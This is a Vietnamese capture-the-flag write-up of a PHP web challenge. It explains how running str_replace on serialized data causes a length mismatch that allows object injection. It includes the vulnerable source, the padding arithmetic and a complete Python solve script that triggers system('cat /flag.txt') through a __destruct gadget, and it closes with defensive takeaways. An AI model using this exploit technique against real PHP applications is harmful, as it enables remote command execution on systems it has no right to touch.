---
title: "UIT Wanna Freshman 2026 — Slopped Wishing Well Revenged"
date: 2026-12-14
draft: false
categories: ["CTF Writeups"]
tags: ["web", "wanna-freshman-2026"]
series: ["UIT Wanna Freshman 2026"]
math: false
toc: true
description: "Toàn bộ logic code của bài này đều được viết trong 1 file duy nhất index.php."
---
# Slopped Wishing Well Revenged

## 1. Challenge Info

| Field | Details |
| :--- | :--- |
| **Name** | `Slopped Wishing Well Revenged` |
| **Category** | `Web` |
| **Author** | `Ahrial` |
| **Competition** | `UIT Wanna Freshman 2026` |
| **Target** | `http://45.122.249.68:10390/` |
| **Environment** | `PHP 7.4 (php:7.4-apache), Apache` |
| **Date Solved** | `14/12/2026` |

## 2. TL;DR

- Toàn bộ logic code của bài này đều được viết trong 1 file duy nhất `index.php`.
- Mục tiêu của bài này là lợi dụng môt lỗi lệch độ dài trong chuối PHP serialization để chèn object `SixSeven`, từ đó `__destruct()` của object sẽ tự động được gọi, thực thì hàm system và đọc flag.

## 2. Recon / Initial Approach

Mở source `index.php`, có một thứ khiến mình chú ý đó là class SixSeven.

```php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
```

`__destruct()` là một method magic tự động được gọi khi một class bị hủy, đây là một sink rõ ràng. Khi object `SixSeven` bị hủy, nếu `$thís-data` là một array và có đủ hai key `params` và `command`, và `params` bằng đúng chuỗi `loveiswar` thì giá tri của `command` sẽ được đưa thẳng vào hàm `system()`. Nói cách khác mục tiêu của  ta là tìm cach tạo được object `SixSeven` với:

```php
$data = [
    "params"  => "loveiswar",
    "command" => "cat /flag.txt"
]
```

Class còn lại là `Wish`, chỉ đơn giản giữ hai property `name` và `wish`. Phần xử lý `POST` mới là chỗ đáng chú ý:

```php

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $name = (string) ($_POST['name'] ?? '');
    $wish = (string) ($_POST['wish'] ?? '');

    if (strpos($name . $wish, 'S:') !== false) {
        $error = 'Unsupported serialization format.';
    } else {
        $wishData = serialize(new Wish($name, $wish));

        # I dont like devobass
        $wishData = str_replace('devobass', 'idontlikethis', $wishData);

        try {
            $output = unserialize($wishData);
        } catch (Throwable $exception) {
            $error = $exception->getMessage();
        }
    }
}
```

Luồng xử lý khá ngắn gọn:

1. Lấy `name` và `wish` do người dùng điều khiển
2. Tạo ra một biến mới `$wishData` bằng cách serialize 2 biến này
3. Thực hiện `str_replace('devobass', 'idontlikethis', $wishData)` trên chuỗi đã serialize.
4. Unserialize chuỗi.

Điểm đáng chú ý ở đây là thứ tự thực hiện, hàm `str_place` thực hiện trên chuỗi đã được serialize. Ta không thấy chỗ nào trực tiếp tạo object `SixSeven` nhưng chuỗi serialize là  do ta kiểm soát và có một hàm `str_place` cho phép ta sửa đổi chuỗi này.

## 3. The Process

### 3.1. Vì sao `str_replace` sau `serialize` lại nguy hiểm?

PHP serialization không giống JSON. Với  mỗi string, PHP ghi kèm độ dài chính xác của  string đó, ví du:

```text
O:4:"Wish":2:{s:4:"name";s:8:"devobass";s:4:"wish";s:5:"hello";}
```

Ở đây `s:8:"devobass"` nghĩa là string có độ dài 8 byte. `unserialize()` sẽ tin vào con số `8` đó và đọc đúng 8 byte tiếp theo, sau đó kiểm tra ký tự kế tiếp có phải là dấu `"` để đóng string hay không.

Bây giờ thử nhập `name = devobass`, `wish = hello`. Sau `str_replace()`, chuỗi trở thành:

```text
O:4:"Wish":2:{s:4:"name";s:8:"idontlikethis";s:4:"wish";s:5:"hello";}
```

Nội dung thật của `name` đã thành `idontlikethis` (13 byte), nhưng metadata vẫn ghi `s:8`. Khi `unserialize()` chạy, nó chỉ đọc 8 byte đầu tiên là `idontlik`, rồi chờ dấu `"` để đóng string. Byte tiếp theo lại là chữ `e`, nên parser báo lỗi và `$output` trở thành `false`, dẫn đến thông báo `Who are you? :(`.

Đây là dead end đầu tiên nếu chỉ đơn giản là thay `devobass` để test. Nhưng chính lỗi lệch độ dài này lại là thứ ta có thể khai thác.

### 3.2. Tính toán payload

Hãy nhìn lại chuỗi lỗi ở trên:

```text
s:8:"idontlikethis";...
     |--------|^
      8 byte   parser mong đợi dấu " ở đây
               nhưng gặp chữ e
```
Nếu ta kiểm soát được phần phía sau parser đọc, ta có thể đặt dấu `"` và `;` vào đúng vị trí để kết thúc string `name` một cách hợp lệ, phần phía sau đó sẽ được `unserialize` hiểu là  một property mới của object `Wish`.


Cụ thể, ta muốn sau khi bị thay thế, chuỗi có dạng:

```text
s:<N>:"<N byte đầu tiên>";s:4:"wish";O:8:"SixSeven":1:{...}}}
                         ^^
                     dấu " đóng string
                     dấu ; kết thúc value của name
```

Phần phía sau dấu `;` chính là một property `wish` mới, nhưng lần này value của nó không phải string mà là object `SixSeven`:

```text
s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

Khi parse xong payload này, `$output->wish` sẽ là một object `SixSeven` có `data` thỏa điều kiện trong `__destruct()`. Ba dấu `}` ở cuối lần lượt đóng array `data`, object `SixSeven` và object `Wish`.

### 3.3. Căn số lần `devobass` cho khớp độ dài

Giờ là phần tính toán. Giả sử ta đặt `n` lần chuỗi `devobass`, theo sau là payload `P` có độ dài `L` byte, và đặt toàn bộ chuỗi này vào trường `name`.

Độ dài ban đầu của `name` là:

```text
N = 8 * n + L
```

Sau khi `str_replace()`, mỗi `devobass` (8 byte) thành `idontlikethis` (13 byte), tức mỗi lần thay làm tăng thêm 5 byte. Phần đầu của nội dung sẽ dài `13 * n` byte, và metadata `s:N` vẫn giữ nguyên giá trị cũ.

Vì `unserialize()` sẽ đọc đúng `N` byte rồi mới kiểm tra dấu `"`, ta muốn nó đọc hết đúng phần `idontlikethis` đầu tiên và dừng ngay trước payload. Tức là:

```text
N = 13 * n
8 * n + L = 13 * n
L = 5 * n
```

Vậy payload phải có độ dài chia hết cho 5, và số lần lặp là `n = L / 5`.

Payload ban đầu dài 114 byte, chưa chia hết cho 5. Ta thêm một dấu cách vào cuối payload thành 115 byte. Khi đó:

```text
L = 115
n = 115 / 5 = 23
```

Kiểm tra lại: `name = "devobass" * 23 + payload` có độ dài `23 * 8 + 115 = 299`. Sau khi thay thế, phần đầu `idontlikethis * 23` có độ dài `23 * 13 = 299`. Vậy `unserialize()` đọc đúng 299 byte, gặp dấu `"` của payload, kết thúc string `name` hợp lệ, rồi parse tiếp object `SixSeven`.

## 4. The Solution

Script solve hoàn chỉnh:

```python
import requests

URL = 'http://45.122.249.68:10395/'
CMD = 'cat /flag.txt'

payload = (
    '";s:4:"wish";O:8:"SixSeven":1:{'
    's:4:"data";a:2:{'
    's:6:"params";s:9:"loveiswar";'
    f's:7:"command";s:{len(CMD)}:"{CMD}";'
    '}}}'
)

if (len(payload) % 5):
    payload += " " * (5 - len(payload) % 5)

name = "devobass" * (len(payload) // 5) + payload
r = requests.post(URL, data={"name":name, "wish":"wish"})
print(r.text)
```

Giải thích nhanh từng phần:

- `payload` bắt đầu bằng `";` để đóng string `name` và kết thúc value của property `name`.
- `s:4:"wish";O:8:"SixSeven":...` tạo property `wish` thứ hai với giá trị là object `SixSeven`.
- Trong `SixSeven`, `data` là array có `params = loveiswar` và `command = cat /flag.txt`.
- Vòng đệm đảm bảo `len(payload) % 5 == 0`. Ký tự đệm nằm sau dấu `}}}` nên chỉ là dữ liệu thừa, không ảnh hưởng đến việc parse object.
- `name` gồm `devobass` lặp `len(payload) // 5` lần, theo sau là payload.

Khi gửi request, output của `system("cat /flag.txt")` được in ra trong response HTML.

![alt text](image.png)

## 5. Flag

```text
W1{hacked_by_devobass_ahrial_bi_lo_flag_sieu_oc_cho}
```

## 6. Takeaways

- **Không bao giờ chạy `str_replace()` trên chuỗi đã serialize.** Serialized string chứa metadata độ dài; sửa nội dung mà không cập nhật metadata sẽ tạo ra lỗi lệch độ dài và có thể dẫn tới object injection.
- **Không `unserialize()` dữ liệu do người dùng kiểm soát**, đặc biệt khi ứng dụng có các magic method nguy hiểm như `__destruct()`, `__wakeup()` hay `__toString()`. Nếu chỉ cần truyền dữ liệu đơn giản, hãy dùng JSON.
- Khi gặp lỗi lệch độ dài trong PHP serialization, hãy nghĩ đến việc **căn độ dài** để parser dừng đúng vị trí mình muốn, thay vì chỉ cố làm parser báo lỗi.
- Filter `S:` chỉ chặn một cách biểu diễn string khác của PHP serialization, không giải quyết được gốc rễ vấn đề là dữ liệu serialize được thay đổi sau khi tạo.
